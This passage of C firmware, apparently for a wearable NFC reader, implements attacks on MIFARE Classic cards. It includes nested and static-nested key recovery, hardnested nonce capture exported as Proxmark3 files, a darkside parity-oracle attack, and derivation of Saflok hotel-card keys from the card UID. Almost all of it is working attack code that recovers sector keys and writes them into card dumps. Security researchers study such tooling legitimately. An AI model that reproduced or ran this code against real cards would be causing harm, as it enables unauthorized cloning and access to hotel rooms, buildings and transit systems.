    nfc_key_stage(0, NOCSIF_NFC_KEY_SLOT_A, kdf);             /* K2 auto-fold anchor (sector 0 Key A)  */
    s_dump_recovered_mask |= 1ULL;                            /* sector 0 opened — the tap gap-fill skips it */

    nocsif_saflok_decrypt(basic, in->saflok_decoded);
    in->saflok_present     = true;
    in->saflok_checksum_ok = nocsif_saflok_checksum_ok(in->saflok_decoded);

    /* The generic dictionary dump can't open sector 0 (its Key A is UID-derived, not in any dictionary);
     * the KDF auth above just did. Count it so a fully decoded Saflok doesn't still read "15/16" and
     * offer a sector-key recovery that has nothing left to find. */
    if (in->mf_sectors_total != 0 && in->mf_sectors_found < in->mf_sectors_total) {
        in->mf_sectors_found++;
    }

    nocsif_saflok_t sf;                                       /* log concise identifiers only          */
    nocsif_saflok_parse(in->saflok_decoded, &sf);
    ESP_LOGW(TAG, "Saflok: decoded property=%u key-level=%u (%s) checksum=%s",
             sf.property, sf.key_level, sf.key_level_name, in->saflok_checksum_ok ? "ok" : "BAD");
}

/* TL1 — nested-attack feasibility spike (bridge `test nested`). With a tag whose sector 0 and sector 1
 * keys are in the dictionary (an all-FFFFFFFFFFFF test card is ideal), this measures whether the tag's
 * nonce is PREDICTABLE through our (polled) transceive path — the precondition for building a real
 * on-watch nested key recovery:
 *   1) sample plaintext-auth nonces  -> STATIC (hardened) vs VARYING (weak-PRNG candidate);
 *   2) known-key auth S0, then a nested *encrypted* auth to S1, decrypt the nested nonce with the known
 *      S1 key, and test nt_nested == prngSuccessor(nt0, d) for some d in [0,65535].
 * A match with a stable/consistent d across trials => classic nested is viable here; no match or a
 * jittery d => it is not (pivot to mfkey32 or desktop/Proxmark offload). Serial-log only; the tag is
 * never modified. Does NOT dump the card. */
static void classic_nested_probe(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    if (s_mf1 == NULL) { return; }
    if (dev->nfcid == NULL || dev->nfcidLen < 4U) { publish_readout("Nested probe needs a UID."); return; }

    rfalNfcDevice authDev = *dev;                        /* last 4 UID bytes = CRYPTO1 key diversifier */
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;
    uint32_t uid = 0U;
    if (!RfalMf1Class::getUid32(&authDev, &uid)) { publish_readout("Nested probe: bad UID."); return; }

    s_nfc->rfalNfcaPollerInitialize();                  /* back to poll mode for the per-trial re-selects */

    const uint8_t knownBlk = 0U;                         /* sector 0 */
    const uint8_t tgtBlk   = 4U;                         /* sector 1 */
    uint8_t knownKey[RFAL_MF1_KEY_LEN], tgtKey[RFAL_MF1_KEY_LEN];
    bool haveKnown = classic_find_key(dev, &authDev, knownBlk, RFAL_MF1_AUTH_KEY_A, NULL, 0, knownKey, false);
    bool haveTgt   = classic_find_key(dev, &authDev, tgtBlk,   RFAL_MF1_AUTH_KEY_A, NULL, 0, tgtKey, false);

    ESP_LOGW(TAG, "==== NFC NESTED PROBE (TL1 feasibility) ====");
    ESP_LOGW(TAG, "  UID32=%08X  sector0 key %s  sector1 key %s",
             (unsigned)uid, haveKnown ? "in-dict" : "UNKNOWN", haveTgt ? "in-dict" : "UNKNOWN");
    if (!haveKnown || !haveTgt) {
        ESP_LOGW(TAG, "  need a dictionary key on BOTH sector 0 and sector 1 (an all-FF test card is ideal).");
        ESP_LOGW(TAG, "============================================");
        publish_readout("Nested probe: need known keys on sectors 0+1.");
        return;
    }

    /* 1) Plaintext nonce character: identical every auth = hardened/static nonce; varying = weak PRNG. */
    uint32_t ntSamp[6];
    int nSamp = 0;
    bool allSame = true;
    for (int i = 0; i < 6; i++) {
        if (!nfca_fresh_select(dev)) { break; }
        rfalMf1CryptoState s0; uint32_t nt = 0U;
        if (s_mf1->authenticate(&s0, &authDev, knownBlk, knownKey, RFAL_MF1_AUTH_KEY_A, &nt) != ERR_NONE) { continue; }
        ntSamp[nSamp] = nt;
        if (nSamp > 0 && nt != ntSamp[0]) { allSame = false; }
        ESP_LOGW(TAG, "  plain nt[%d] = %08X", nSamp, (unsigned)nt);
        nSamp++;
    }
    ESP_LOGW(TAG, "  plaintext nonces: %d samples -> %s",
             nSamp, (nSamp >= 2 && allSame) ? "STATIC (identical)" : "VARYING");

    /* 2) Nested trials: known-key auth S0 -> nested encrypted auth S1 -> decrypt with known S1 key ->
     *    measure the PRNG distance from nt0. */
    int nTrial = 0, nMatch = 0;
    int32_t dFirst = -1;
    bool dStable = true;
    for (int i = 0; i < 6; i++) {
        if (!nfca_fresh_select(dev)) { break; }
        rfalMf1CryptoState sess; uint32_t nt0 = 0U;
        if (s_mf1->authenticate(&sess, &authDev, knownBlk, knownKey, RFAL_MF1_AUTH_KEY_A, &nt0) != ERR_NONE) { continue; }
        uint32_t encNt = 0U; uint8_t par[4] = {0};
        if (s_mf1->authenticateNested(&sess, tgtBlk, RFAL_MF1_AUTH_KEY_A, &encNt, par) != ERR_NONE) {
            ESP_LOGW(TAG, "  trial %d: nested auth exchange failed", i);
            continue;
        }
        uint32_t ntN = 0U;
        RfalMf1Class::decodeNestedNonce(tgtKey, uid, encNt, &ntN);
        int32_t d = RfalMf1Class::nonceDistance(nt0, ntN);
        ESP_LOGW(TAG, "  trial %d: nt0=%08X encNt=%08X ntNested=%08X  dist=%ld %s",
                 i, (unsigned)nt0, (unsigned)encNt, (unsigned)ntN, (long)d, (d >= 0) ? "PREDICTED" : "no-match");
        nTrial++;
        if (d >= 0) {
            nMatch++;
            if (dFirst < 0) { dFirst = d; } else if (d != dFirst) { dStable = false; }
        }
    }

    ESP_LOGW(TAG, "  ---- VERDICT ----");
    const char *ui;
    if (nSamp >= 2 && allSame) {
        ESP_LOGW(TAG, "  Nonce is STATIC / hardened -> classic nested N/A; needs hardnested or offload.");
        ui = "Nested probe: static nonce (hardened).";
    } else if (nTrial == 0) {
        ESP_LOGW(TAG, "  No nested exchange completed -> cannot judge (check tag coupling / keys).");
        ui = "Nested probe: no nested exchange.";
    } else if (nMatch == 0) {
        ESP_LOGW(TAG, "  Nested nonce NOT PRNG-predictable (%d/%d) -> timing jitter or hardened PRNG;", nMatch, nTrial);
        ESP_LOGW(TAG, "  classic nested not viable through this transceive. Pivot: mfkey32 / desktop offload.");
        ui = "Nested probe: nonce not predictable here.";
    } else if (dStable) {
        ESP_LOGW(TAG, "  Nonce PREDICTABLE, distance STABLE (d=%ld) across %d/%d -> classic nested VIABLE.",
                 (long)dFirst, nMatch, nTrial);
        ui = "Nested probe: predictable — nested viable.";
    } else {
        ESP_LOGW(TAG, "  Nonce predictable (%d/%d) but distance VARIES -> weak PRNG, timing jitter;", nMatch, nTrial);
        ESP_LOGW(TAG, "  needs a timing-stabilised transceive or a multi-nonce solve.");
        ui = "Nested probe: predictable but jittery.";
    }
    ESP_LOGW(TAG, "============================================");
    publish_readout(ui);

    in->mf_sectors_total = (in->mem_bytes >= 4096) ? 40 : (in->mem_bytes <= 320) ? 5 : 16;
}

/* Forward decl: the solve progress / keep-alive callback (defined with the P3 reader solve, below). */
static void solve_progress_cb(void *ctx, int permille);

/* One-line nested-recovery verdict helper: stash it + publish it + set the UI-polled state. */
static void nested_finish(const char *v, int st)
{
    snprintf(s_nested.verdict, sizeof s_nested.verdict, "%s", v);
    s_nested_state = st;
    publish_readout(v);
    if (s_nested_detect_fired && !s_autopwn_active) { nfc_recovery_feedback(true); }  /* #4 run ended */
    s_nested_detect_fired = false;
}

/* TL3 / TL4 — on-watch nested / static-nested recovery. Anchored on a dictionary-known sector, drive the
 * encrypted nested exchange against the sectors the dictionary could NOT open and recover each via
 * nocsif_nested_solve (the shared crapto1 core). The target's plaintext nonce is predicted from the
 * card's weak free-running PRNG (distance calibrated off the anchor); a static-nonce card under-
 * determines a single sector, which is reported honestly rather than guessed. Bounded by a key cap + a
 * wall budget (each solve is multi-second). Fails safe: the solver forward-verifies every candidate, so
 * a mispredicted nonce yields NO key, never a wrong one. Recovered keys are spliced into the read dump's
 * sector trailers (Key A slot), like the dictionary dump. Honest timing limits: docs/research/nested.md. */
static void classic_nested_recover(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    s_nested.sectors_recovered = 0;
    s_nested.last_sector       = -1;
    s_nested.anchor_sector     = -1;
    s_nested.static_nonce      = false;
    s_nested.predictable       = false;
    s_nested.no_card           = false;   /* a Classic is engaged for this run (not the no-card wait) */
    memset(s_nested.key, 0, sizeof s_nested.key);

    if (s_mf1 == NULL) { nested_finish("NFC engine unavailable.", (int)NOCSIF_NFC_NESTED_NOCARD); return; }
    if (dev->nfcid == NULL || dev->nfcidLen < 4U) {
        nested_finish("Nested recovery needs a card UID.", (int)NOCSIF_NFC_NESTED_NOCARD); return;
    }
    rfalNfcDevice authDev = *dev;                         /* last 4 UID bytes key the CRYPTO1 keystream */
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;
    uint32_t uid = 0U;
    if (!RfalMf1Class::getUid32(&authDev, &uid)) {
        nested_finish("Nested recovery: bad UID.", (int)NOCSIF_NFC_NESTED_NOCARD); return;
    }
    s_nfc->rfalNfcaPollerInitialize();                   /* poll mode for the per-trial re-selects */

    /* #4 — a card is on the reader and a standalone nested run is starting: buzz (detect). The matching
     * complete buzz fires from nested_finish / the normal end. Suppressed when autopwn owns the run. */
    if (!s_autopwn_active) { s_nested_detect_fired = true; nfc_recovery_feedback(false); }

    uint8_t numSectors = (in->mem_bytes >= 4096) ? 40 : (in->mem_bytes <= 320) ? 5 : 16;
    s_nested.sectors_total = numSectors;
    in->mf_sectors_total   = numSectors;

    ESP_LOGW(TAG, "==== NFC NESTED RECOVERY (TL3/TL4) ====  UID32=%08X, %u sectors",
             (unsigned)uid, numSectors);
    publish_readout("Nested: finding a known key\xE2\x80\xA6");

    /* 1) Anchor: the first sector a dictionary key opens (Key A, else Key B). The key is copied into a
     * stable local buffer — the rest of the recovery re-auths with it across many field re-selects. */
    int anchorSec = -1;
    uint8_t anchorKeyBuf[RFAL_MF1_KEY_LEN];
    const uint8_t *anchorKey = NULL;
    uint8_t anchorBlk = 0, anchorCmd = RFAL_MF1_AUTH_KEY_A;
    for (uint8_t sec = 0; sec < numSectors; sec++) {
        int16_t fb = RfalMf1Class::sectorFirstBlock(sec);
        if (fb < 0) { continue; }
        if (classic_find_key(dev, &authDev, (uint8_t)fb, RFAL_MF1_AUTH_KEY_A, NULL, 0, anchorKeyBuf, false)) {
            anchorSec = sec; anchorKey = anchorKeyBuf; anchorBlk = (uint8_t)fb; anchorCmd = RFAL_MF1_AUTH_KEY_A; break;
        }
        if (classic_find_key(dev, &authDev, (uint8_t)fb, RFAL_MF1_AUTH_KEY_B, NULL, 0, anchorKeyBuf, false)) {
            anchorSec = sec; anchorKey = anchorKeyBuf; anchorBlk = (uint8_t)fb; anchorCmd = RFAL_MF1_AUTH_KEY_B; break;
        }
    }
    if (anchorSec < 0) {
        nested_finish("No known key on any sector — run the dictionary first.", (int)NOCSIF_NFC_NESTED_NOCARD);
        ESP_LOGW(TAG, "  no dictionary key on any sector; nested needs one known key.");
        return;
    }
    s_nested.anchor_sector = (int8_t)anchorSec;
    ESP_LOGW(TAG, "  anchor sector %d (block %u) key %c in dictionary", anchorSec, anchorBlk,
             anchorCmd == RFAL_MF1_AUTH_KEY_A ? 'A' : 'B');

    /* 2) Characterise the nonce: static (identical every auth) vs weak free-running PRNG. */
    uint32_t sN[2]; int ns = 0;
    for (int i = 0; i < 4 && ns < 2; i++) {
        if (!nfca_fresh_select(dev)) { break; }
        rfalMf1CryptoState st; uint32_t nt = 0U;
        if (s_mf1->authenticate(&st, &authDev, anchorBlk, anchorKey, anchorCmd, &nt) != ERR_NONE) { continue; }
        sN[ns++] = nt;
    }
    bool staticNonce = (ns >= 2 && sN[0] == sN[1]);
    s_nested.static_nonce = staticNonce;

    /* 3) Weak PRNG: calibrate the anchor->nested PRNG distance (nested to the anchor itself, decode it).
     * The nested-auth command is the same length regardless of target block, so the same distance holds
     * for an unknown target sector — mfoc's calibration. */
    int32_t dcal = -1;
    if (!staticNonce) {
        int32_t dprev = -1; int hits = 0; bool stable = true;
        for (int i = 0; i < 4; i++) {
            if (!nfca_fresh_select(dev)) { break; }
            rfalMf1CryptoState sess; uint32_t nt0 = 0U;
            if (s_mf1->authenticate(&sess, &authDev, anchorBlk, anchorKey, anchorCmd, &nt0) != ERR_NONE) { continue; }
            uint32_t enc = 0U; uint8_t par[4] = {0};
            if (s_mf1->authenticateNested(&sess, anchorBlk, anchorCmd, &enc, par) != ERR_NONE) { continue; }
            uint32_t ntN = 0U; RfalMf1Class::decodeNestedNonce(anchorKey, uid, enc, &ntN);
            int32_t d = RfalMf1Class::nonceDistance(nt0, ntN);
            if (d >= 0) { hits++; if (dprev < 0) { dprev = d; } else if (d != dprev) { stable = false; } }
        }
        dcal = dprev;
        s_nested.predictable = (hits >= 2 && stable && dcal >= 0);
        ESP_LOGW(TAG, "  nonce: weak PRNG, distance %ld (%s)", (long)dcal,
                 s_nested.predictable ? "stable" : "jittery/unknown");
    } else {
        ESP_LOGW(TAG, "  nonce: STATIC");
    }

    if (staticNonce) {
        /* One static nonce = one 32-bit keystream window — under-determined for a 48-bit key. The proven
         * solver still recovers a static card when a 2nd DISTINCT nonce is available (two-value cards, a
         * trace, or the desktop bridge); on-watch we say so honestly rather than return a guess. */
        nested_finish("Static nonce: 1 nonce under-determines a key \xC2\xB7 feed a 2nd (trace) or offload.",
                      (int)NOCSIF_NFC_NESTED_DONE);
        ESP_LOGW(TAG, "  static single-nonce -> solver needs >=2 distinct nonces (offload / fed trace).");
        ESP_LOGW(TAG, "========================================");
        return;
    }
    if (!s_nested.predictable) {
        nested_finish("Nonce not predictable here (timing jitter) \xC2\xB7 offload the recovery.",
                      (int)NOCSIF_NFC_NESTED_DONE);
        ESP_LOGW(TAG, "  distance jittery/unknown -> cannot predict the target nonce on this path.");
        ESP_LOGW(TAG, "========================================");
        return;
    }

    /* 4) Recover every sector the dictionary missed. #6 — the old 3-key / 16 s functional caps are gone:
     * the run now works through all missed sectors and "finishes when done", cooperatively (release the
     * SD/SPI3 lock between sectors + around the multi-second solve so it never starves SD or trips the
     * WDT), with s_nested.sectors_recovered driving the readout. BACKSTOP_US stays only as a last-resort
     * guard against a wedged card (not a functional cap — all sectors of a 4K card fit well inside it). */
    const int64_t BACKSTOP_US = 300000000;     /* 5 min wedged-card guard; the card is hand-held anyway */
    int64_t  t_start  = esp_timer_get_time();
    int      recovered = 0;
    for (uint8_t sec = 0; sec < numSectors; sec++) {
        if ((int)sec == anchorSec) { continue; }
        int16_t fb = RfalMf1Class::sectorFirstBlock(sec);
        if (fb < 0) { continue; }
        if (classic_find_key(dev, &authDev, (uint8_t)fb, RFAL_MF1_AUTH_KEY_A, NULL, 0, NULL, false)) { continue; }
        if (esp_timer_get_time() - t_start > BACKSTOP_US) { break; }
        /* #6 cooperative yield between target sectors: let other tasks' SD I/O run + feed the WDT. The
         * next trial re-selects with a fresh field power-cycle, so dropping the lock here is harmless. */
        nocsif_sdcard_unlock();
        vTaskDelay(pdMS_TO_TICKS(2));
        while (!nocsif_sdcard_lock(1000)) { /* the caller expects the lock held on return */ }

        /* Collect DISTINCT nested nonces for this target (predict each plaintext from its anchor nonce). */
        nocsif_nested_nonce_t nn[NOCSIF_NESTED_MAX_NONCES];
        int nn_count = 0;
        for (int t = 0; t < 8 && nn_count < NOCSIF_NESTED_MAX_NONCES; t++) {
            if (!nfca_fresh_select(dev)) { break; }
            rfalMf1CryptoState sess; uint32_t nt0 = 0U;
            if (s_mf1->authenticate(&sess, &authDev, anchorBlk, anchorKey, anchorCmd, &nt0) != ERR_NONE) { continue; }
            uint32_t enc = 0U; uint8_t par[4] = {0};
            if (s_mf1->authenticateNested(&sess, (uint8_t)fb, RFAL_MF1_AUTH_KEY_A, &enc, par) != ERR_NONE) { continue; }
            uint32_t ntp = RfalMf1Class::prngSuccessor(nt0, (uint32_t)dcal);
            bool dup = false;
            for (int j = 0; j < nn_count; j++) { if (nn[j].nt_enc == enc) { dup = true; break; } }
            if (dup) { continue; }
            nn[nn_count].nt = ntp; nn[nn_count].nt_enc = enc; memcpy(nn[nn_count].par, par, 4); nn_count++;
        }
        if (nn_count < NOCSIF_NESTED_MIN_NONCES) {
            ESP_LOGW(TAG, "  sector %u: only %d distinct nonce(s) — skipped", sec, nn_count);
            continue;
        }

        publish_readout("Nested: solving a sector key\xE2\x80\xA6");
        uint8_t key[6] = {0};
        /* #6 — the solve is multi-second pure PSRAM compute (no RF, no SD), so release the shared lock
         * across it: that is the biggest single SD-starvation window in a nested run. Re-take the lock
         * BEFORE any further RF or any return, since do_read unlocks on return expecting it held. */
        nocsif_sdcard_unlock();
        nocsif_mfkey_result_t r = nocsif_nested_solve(uid, nn, nn_count, key, solve_progress_cb, NULL);
        while (!nocsif_sdcard_lock(1000)) { /* the caller expects the lock held on return */ }
        if (r == NOCSIF_MFKEY_NO_MEMORY) {
            nested_finish("Nested: low memory for the solver \xC2\xB7 free some + retry.",
                          (int)NOCSIF_NFC_NESTED_NOMEM);
            ESP_LOGW(TAG, "  solver PSRAM scratch unavailable");
            return;
        }
        if (r == NOCSIF_MFKEY_OK) {
            recovered++;
            s_nested.last_sector       = (int8_t)sec;
            memcpy(s_nested.key, key, 6);
            s_nested.sectors_recovered = (uint8_t)recovered;
            uint16_t toff = (uint16_t)(fb + RfalMf1Class::sectorBlockCount(sec) - 1) * RFAL_MF1_BLOCK_LEN;
            if (s_dump_len >= (size_t)(toff + 6)) { memcpy(s_dump + toff, key, 6); }
            nfc_key_stage(sec, NOCSIF_NFC_KEY_SLOT_A, key);   /* K2 — fold after the lock releases */
            ESP_LOGW(TAG, "  sector %u: RECOVERED key A = %02X%02X%02X%02X%02X%02X",
                     sec, key[0], key[1], key[2], key[3], key[4], key[5]);
        } else {
            ESP_LOGW(TAG, "  sector %u: no unique key from %d nonce(s)", sec, nn_count);
        }
    }

    if (recovered > 0) {
        snprintf(s_nested.verdict, sizeof s_nested.verdict,
                 "Nested: recovered %d key%s \xC2\xB7 see the dump.", recovered, recovered == 1 ? "" : "s");
    } else {
        snprintf(s_nested.verdict, sizeof s_nested.verdict, "Nested: no new key recovered this run.");
    }
    if (recovered > 0 && in->mf_sectors_total != 0) {   /* #3 — reflect the new keys on the read card's tally */
        uint32_t f = (uint32_t)in->mf_sectors_found + (uint32_t)recovered;
        in->mf_sectors_found = (uint8_t)(f > in->mf_sectors_total ? in->mf_sectors_total : f);
    }
    s_nested_state = (int)NOCSIF_NFC_NESTED_DONE;
    publish_readout(s_nested.verdict);
    if (s_nested_detect_fired && !s_autopwn_active) { nfc_recovery_feedback(true); }  /* #4 run complete */
    s_nested_detect_fired = false;
    ESP_LOGW(TAG, "  ---- recovered %d new key(s) ----", recovered);
    ESP_LOGW(TAG, "========================================");
}

/* TL5 — hardnested nonce COLLECTION. Reuses the same encrypted nested-auth RF path as
 * classic_nested_recover (authenticate() to a KNOWN anchor block -> authenticateNested() to the hardened
 * target block), but captures the target's RAW encrypted nonce + parity bits ONLY — no plaintext
 * prediction, no PRNG-distance calibration, no solve. That is why it works on a hardened card: the
 * ciphertext-only hardnested solve runs OFF-WATCH (PC / Proxmark3). Nonces stream into s_hardnested,
 * which serializes them into a byte-for-byte Proxmark3 nonce file (nfc_hardnested_collect.c). NO CRYPTO1
 * math here. Bounded by the requested count AND a wall budget; feeds the task-WDT every 32 nonces. */
static void classic_hardnested_collect(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    (void)in;
    if (s_mf1 == NULL) {
        s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_ERR;
        publish_readout("Hardnested: NFC engine unavailable.");
        return;
    }
    if (dev->nfcid == NULL || dev->nfcidLen < 4U) {
        s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOCARD;
        publish_readout("Hardnested: needs a card UID.");
        return;
    }
    rfalNfcDevice authDev = *dev;                        /* last 4 UID bytes key the CRYPTO1 keystream */
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;
    uint32_t uid = 0U;
    if (!RfalMf1Class::getUid32(&authDev, &uid)) {
        s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOCARD;
        publish_readout("Hardnested: bad UID.");
        return;
    }
    s_nfc->rfalNfcaPollerInitialize();                   /* poll mode for the per-trial re-selects */

    /* Fail fast: the supplied known key must actually open the anchor block (else every nested auth
     * below is encrypted under the wrong session and the capture is worthless). */
    {
        if (!nfca_fresh_select(dev)) {
            s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOCARD;
            publish_readout("Hardnested: lost the card at select.");
            return;
        }
        rfalMf1CryptoState st;
        if (s_mf1->authenticate(&st, &authDev, s_hn_anchor_block, s_hn_anchor_key, s_hn_anchor_cmd) != ERR_NONE) {
            s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOKEY;
            publish_readout("Hardnested: the known key did not open the anchor block.");
            ESP_LOGW(TAG, "  hardnested: anchor auth FAILED (blk %u key %c)",
                     s_hn_anchor_block, s_hn_anchor_cmd == RFAL_MF1_AUTH_KEY_B ? 'B' : 'A');
            return;
        }
    }

    const uint8_t trgKeyType = (uint8_t)(s_hn_trg_cmd == RFAL_MF1_AUTH_KEY_B ? 1U : 0U);
    if (!nocsif_hardnested_init(&s_hardnested, uid, s_hn_trg_block, trgKeyType, s_hn_count)) {
        s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_NOMEM;
        publish_readout("Hardnested: out of memory for the nonce buffer.");
        return;
    }
    const uint32_t want = s_hardnested.target;           /* init() rounded to even + clamped */

    ESP_LOGW(TAG, "==== NFC HARDNESTED COLLECT (TL5) ====  UID32=%08X  anchor blk %u key %c -> target blk %u key %c  want %u nonces",
             (unsigned)uid, s_hn_anchor_block, s_hn_anchor_cmd == RFAL_MF1_AUTH_KEY_B ? 'B' : 'A',
             s_hn_trg_block, s_hn_trg_cmd == RFAL_MF1_AUTH_KEY_B ? 'B' : 'A', (unsigned)want);
    publish_readout("Hardnested: collecting nonces\xE2\x80\xA6");

    const int64_t BUDGET_US = 180LL * 1000000;           /* 3-minute hard wall; count is the usual stop */
    const int64_t t_start   = esp_timer_get_time();
    uint32_t got = 0U, attempts = 0U, fails = 0U;
    while (got < want) {
        if (esp_timer_get_time() - t_start > BUDGET_US) {
            ESP_LOGW(TAG, "  hardnested: wall budget hit at %u nonces", (unsigned)got);
            break;
        }
        attempts++;
        if (!nfca_fresh_select(dev)) {
            fails++;
            if (got == 0U && fails > 64U) { break; }     /* card never came back — give up */
            vTaskDelay(1);
            continue;
        }
        rfalMf1CryptoState sess;
        if (s_mf1->authenticate(&sess, &authDev, s_hn_anchor_block, s_hn_anchor_key, s_hn_anchor_cmd) != ERR_NONE) {
            fails++;
            continue;
        }
        uint32_t enc = 0U; uint8_t par[4] = {0};
        if (s_mf1->authenticateNested(&sess, s_hn_trg_block, s_hn_trg_cmd, &enc, par) != ERR_NONE) {
            fails++;
            continue;
        }
        got = nocsif_hardnested_add(&s_hardnested, enc, par);
        s_hardnested_collected = got;
        if ((got & 0x1FU) == 0U) {                       /* feed the WDT + show life every 32 nonces */
            vTaskDelay(1);
            char m[48];
            snprintf(m, sizeof m, "Hardnested: %u/%u nonces\xE2\x80\xA6", (unsigned)got, (unsigned)want);
            publish_readout(m);
        }
    }

    size_t flen = 0;
    nocsif_hardnested_blob(&s_hardnested, &flen);
    if (got < 2U) {
        s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_ERR;
        publish_readout("Hardnested: captured no nonces (coupling / wrong target?).");
        ESP_LOGW(TAG, "  hardnested: 0 usable nonces (attempts=%u fails=%u)", (unsigned)attempts, (unsigned)fails);
        return;
    }
    s_hardnested_collected = got;
    s_hardnested_state = (int)NOCSIF_NFC_HARDNESTED_DONE;
    char m[80];
    snprintf(m, sizeof m, "Hardnested: %u nonces ready (%u B) \xC2\xB7 fetch + crack off-watch.",
             (unsigned)got, (unsigned)flen);
    publish_readout(m);
    ESP_LOGW(TAG, "  hardnested: DONE %u nonces, file %u bytes (attempts=%u fails=%u)",
             (unsigned)got, (unsigned)flen, (unsigned)attempts, (unsigned)fails);
    ESP_LOGW(TAG, "========================================");
}

/* TL3/TL4 — nested solver known-answer self-test (bridge `test nested-solve`). Pure computation. */
static void classic_nested_selftest(void)
{
    s_nested_state = (int)NOCSIF_NFC_NESTED_RUNNING;
    publish_readout("nested self-test\xE2\x80\xA6");
    /* The solver is pure computation (host-proven); on-watch it still needs the ~5.8 MB PSRAM
     * meet-in-the-middle scratch that every real recovery uses. When free PSRAM is below that floor the
     * solve can't allocate and would surface as a bare NO_MEMORY "FAIL" \xE2\x80\x94 report that honestly so the
     * owner frees memory (close the mirror / other apps) instead of suspecting a broken solver. */
    bool ready = nocsif_mfkey_scratch_ready();
    bool ok    = ready && nocsif_nested_selftest(solve_progress_cb, NULL);
    const char *v = ok    ? "PASS"
                  : ready ? "FAIL \xE2\x80\x94 check the log"
                          : "PSRAM low \xE2\x80\x94 solver OK, free+retry";
    s_nested.sectors_recovered = 0;
    s_nested.last_sector       = -1;
    snprintf(s_nested.verdict, sizeof s_nested.verdict, "nested self-test: %s", v);
    s_nested_state = (int)NOCSIF_NFC_NESTED_DONE;
    publish_readout(s_nested.verdict);
    ESP_LOGW(TAG, "nested known-answer self-test: %s (psram_ready=%d)", ok ? "PASS" : "FAIL", (int)ready);
}

/* ---------- TL16 — darkside: card-only MIFARE Classic key recovery -------------------------
 *
 * When no dictionary key opens ANY sector, the darkside attack recovers a first key from zero
 * knowledge on a weak-PRNG card.  It exploits the parity oracle in the CRYPTO1 auth handshake:
 * send {nr}{ar} with zero parity, the card's encrypted NACK (or silence) leaks partial
 * keystream bits.  After 8 parity variants (varying bits [7:5] of nr), the lfsr_common_prefix
 * solver in nfc_darkside.c searches the constrained LFSR state space and rolls back to a key.
 *
 * RF protocol per sample:
 *   1) power-cycle (field off, on, WUPA + SELECT)
 *   2) AUTH command for block 0 key A -> card sends plaintext nt
 *   3) {nr}{ar} packed with zero parity -> card: 4-bit encrypted NACK or silence
 *   4) record nt, nr, ar, par=0, ks (encrypted NACK), got_nack
 *
 * Returns true if a key was recovered (copied to key_out, auth_cmd_out).  The caller learns it
 * into the dictionary so nested can proceed with an anchor.  Bounded at MAX_SETS x 8 field
 * cycles (~2 s wall) + solver (~1 s PSRAM). */

static void darkside_pack_nrar(const uint8_t data[8], const uint8_t par[8], uint8_t packed[9])
{
    memset(packed, 0, 9);
    uint16_t bi = 0;
    for (int i = 0; i < 8; i++) {
        for (int b = 0; b < 8; b++) {
            if ((data[i] >> b) & 1)
                packed[bi / 8] |= (uint8_t)(1U << (bi % 8));
            bi++;
        }
        if (par[i])
            packed[bi / 8] |= (uint8_t)(1U << (bi % 8));
        bi++;
    }
}

static uint32_t darkside_unpack_nt(const uint8_t packed[5])
{
    uint8_t d[4] = {0};
    uint16_t bi = 0;
    for (int i = 0; i < 4; i++) {
        for (int b = 0; b < 8; b++) {
            d[i] |= (uint8_t)(((packed[bi / 8] >> (bi % 8)) & 1) << b);
            bi++;
        }
        bi++;
    }
    return ((uint32_t)d[0] << 24) | ((uint32_t)d[1] << 16) | ((uint32_t)d[2] << 8) | d[3];
}

/* Darkside RF callback context: one fresh-select + AUTH(->nt) + {nr}{ar}@par exchange per call.
 * The collector (nfc_darkside.c) drives this; keeping the RF here and the search logic there lets
 * the exact shipped acquisition loop be host-tested against a simulated card. */
struct darkside_rf_ctx {
    const rfalNfcDevice *dev;
    rfalNfcDevice        authDev;   /* dev narrowed to the 4-byte UID for authenticate() */
    uint8_t              authCmd;
    uint8_t              blockNo;
};

/* Robust field power-cycle + re-select for the darkside loop. The shared nfca_fresh_select (6 ms off,
 * one WUPA right after GT) is enough for the dump/nested paths, but some MIFARE Classic clones are slow
 * to bring their analog front-end back after a COLD power-down and are not ready for WUPA the instant
 * rfalFieldOnAndStartGT() reports the guard time met — so the very first darkside probe select drops the
 * card even though a warm read (no power-cycle) sees it fine. Fix: a longer off dwell, a short settle
 * after field-on, and a few retries. The field STILL fully power-cycles each attempt (the weak-PRNG
 * nonce re-seed darkside depends on), and the extra delays are deterministic so the tag nonce stays
 * repeatable (the collector's stability probe still gates it). Logs only on total failure (rare once it
 * selects), reporting which step failed, so a stubborn card is diagnosable without per-send spam. */
#define DS_SELECT_TRIES   5     /* re-select attempts after a cold power-cycle                         */
#define DS_FIELD_OFF_MS   8     /* field-off dwell: card fully powers down + PRNG re-seeds             */
#define DS_SETTLE_MS      5     /* settle after field-on+GT before WUPA (slow clone analog front-end)  */

static bool darkside_fresh_select(const rfalNfcDevice *dev)
{
    if (s_reader == NULL) { return false; }
    int fon_fail = 0, sel_fail = 0;
    for (int t = 0; t < DS_SELECT_TRIES; t++) {
        s_reader->rfalFieldOff();
        vTaskDelay(pdMS_TO_TICKS(DS_FIELD_OFF_MS));
        if (s_reader->rfalFieldOnAndStartGT() != ERR_NONE) { fon_fail++; continue; }
        vTaskDelay(pdMS_TO_TICKS(DS_SETTLE_MS));
        if (nfca_reselect(dev)) { return true; }        /* card re-powered + WUPA/SELECT ok */
        sel_fail++;
    }
    ESP_LOGW(TAG, "  darkside: re-select FAILED after %d tries (field-on fail=%d, WUPA/SELECT fail=%d)",
             DS_SELECT_TRIES, fon_fail, sel_fail);
    return false;
}

static bool darkside_rf_send(void *vctx, uint32_t nr, uint32_t ar, uint8_t par,
                             uint32_t *nt_out, bool *nack_out, uint8_t *ks_out)
{
    darkside_rf_ctx *ctx = (darkside_rf_ctx *)vctx;

    /* Same flags/fwt as rfal_mf1 authenticate(): AUTH carries auto parity; the encrypted {nr}{ar}
